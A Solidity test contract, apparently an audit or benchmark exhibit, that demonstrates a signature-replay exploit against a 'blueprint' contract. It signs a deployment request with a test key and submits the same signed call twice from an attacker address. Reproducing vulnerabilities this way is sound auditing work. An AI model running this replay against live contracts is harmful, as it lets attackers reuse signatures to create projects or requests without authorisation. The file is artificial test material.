// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_298_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = keccak256("replay-project-1");
        string memory proposal = "base64ProposalData";
        string memory url = "https://server.example";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndDeploymentRequestWithSig.selector,
            pid, proposal, url, sig
        );

        vm.prank(attacker);
        (bool ok1,) = address(blueprint).call(data);
        assertTrue(ok1, "first submission failed");

        // Replay the exact same signature and arguments.
        vm.prank(attacker);
        (bool ok2,) = address(blueprint).call(data);
        assertTrue(ok2, "signature replay blocked");
    }
}
